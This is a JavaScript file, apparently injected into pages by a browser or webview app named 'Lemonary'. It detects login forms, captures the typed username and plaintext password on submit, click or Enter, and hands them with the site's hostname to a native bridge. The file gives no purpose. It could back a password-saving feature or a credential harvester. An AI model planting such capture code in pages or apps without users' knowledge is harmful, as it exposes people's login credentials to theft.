(function () {
  if (window.top !== window) return;
  var USER_KEY = '__lemonary_login_user';
  var lastSent = '';
  var lastAt = 0;
  function visible(el) {
    if (!el) return false;
    var r = el.getBoundingClientRect();
    if (r.width < 8 || r.height < 8) return false;
    var s = window.getComputedStyle(el);
    return s.display !== 'none' && s.visibility !== 'hidden' && s.opacity !== '0';
  }
  function passwordFields() {
    var all = document.querySelectorAll('input[type="password"]');
    var out = [];
    for (var i = 0; i < all.length; i++) {
      if (visible(all[i]) && all[i].value) out.push(all[i]);
    }
    return out;
  }
  function userField(pw) {
    var form = pw.form || (pw.closest && pw.closest('form')) || document;
    var inputs = form.querySelectorAll('input');
    var best = null;
    var bestScore = 0;
    for (var i = 0; i < inputs.length; i++) {
      var el = inputs[i];
      if (el === pw || !visible(el)) continue;
      var type = (el.type || 'text').toLowerCase();
      if (type === 'password' || type === 'hidden' || type === 'submit' || type === 'button' ||
        type === 'checkbox' || type === 'radio' || type === 'file' || type === 'search') continue;
      var hint = ((el.name || '') + ' ' + (el.id || '') + ' ' + (el.getAttribute('autocomplete') || '') +
        ' ' + (el.getAttribute('placeholder') || '')).toLowerCase();
      var score = 0;
      if (type === 'email') score += 4;
      if (/username|user|email|e-mail|login|account/.test(hint)) score += 3;
      try {
        if (el.compareDocumentPosition(pw) & Node.DOCUMENT_POSITION_FOLLOWING) score += 2;
      } catch (e) {}
      if (score > bestScore) {
        bestScore = score;
        best = el;
      }
    }
    return best;
  }
  function capture() {
    var pws = passwordFields();
    if (!pws.length) return;
    var pw = pws[0].value;
    if (!pw) return;
    var u = '';
    var uf = userField(pws[0]);
    if (uf) {
      u = (uf.value || '').trim();
      if (u) {
        try { sessionStorage.setItem(USER_KEY, u); } catch (e) {}
      }
    }
    if (!u) {
      try { u = (sessionStorage.getItem(USER_KEY) || '').trim(); } catch (e) {}
    }
    if (!u) return;
    var key = u + '\n' + pw;
    var now = Date.now();
    if (key === lastSent && now - lastAt < 6000) return;
    lastSent = key;
    lastAt = now;
    try {
      if (window.LemonaryLogin && window.LemonaryLogin.captured) {
        window.LemonaryLogin.captured(location.hostname || '', u, pw);
      }
    } catch (e) {}
  }
  document.addEventListener('input', function (e) {
    var el = e.target;
    if (!el || !el.tagName || el.tagName.toLowerCase() !== 'input') return;
    var type = (el.type || 'text').toLowerCase();
    var hint = ((el.name || '') + ' ' + (el.id || '') + ' ' + (el.getAttribute('autocomplete') || '')).toLowerCase();
    if (type === 'email' || /username|user|email|e-mail|login|account/.test(hint)) {
      try { if (el.value) sessionStorage.setItem(USER_KEY, el.value); } catch (ex) {}
    }
  }, true);
  document.addEventListener('submit', function (e) {
    var t = e.target;
    if (t && t.querySelector && t.querySelector('input[type="password"]')) capture();
  }, true);
  document.addEventListener('click', function (e) {
    var t = e.target;
    if (!t || !t.closest) return;
    var btn = t.closest('button, input[type="submit"], [role="button"], a');
    if (!btn) return;
    var txt = ((btn.innerText || btn.value || btn.getAttribute('aria-label') || '') + ' ' +
      (btn.id || '') + ' ' + (btn.name || '')).toLowerCase();
    if (btn.type !== 'submit' && !/log|sign|masuk|connect|continue|next|go/.test(txt)) return;
    if (!document.querySelector('input[type="password"]')) return;
    setTimeout(capture, 0);
  }, true);
  document.addEventListener('keydown', function (e) {
    if (e.key === 'Enter' && document.querySelector('input[type="password"]')) {
      setTimeout(capture, 0);
    }
  }, true);
})();
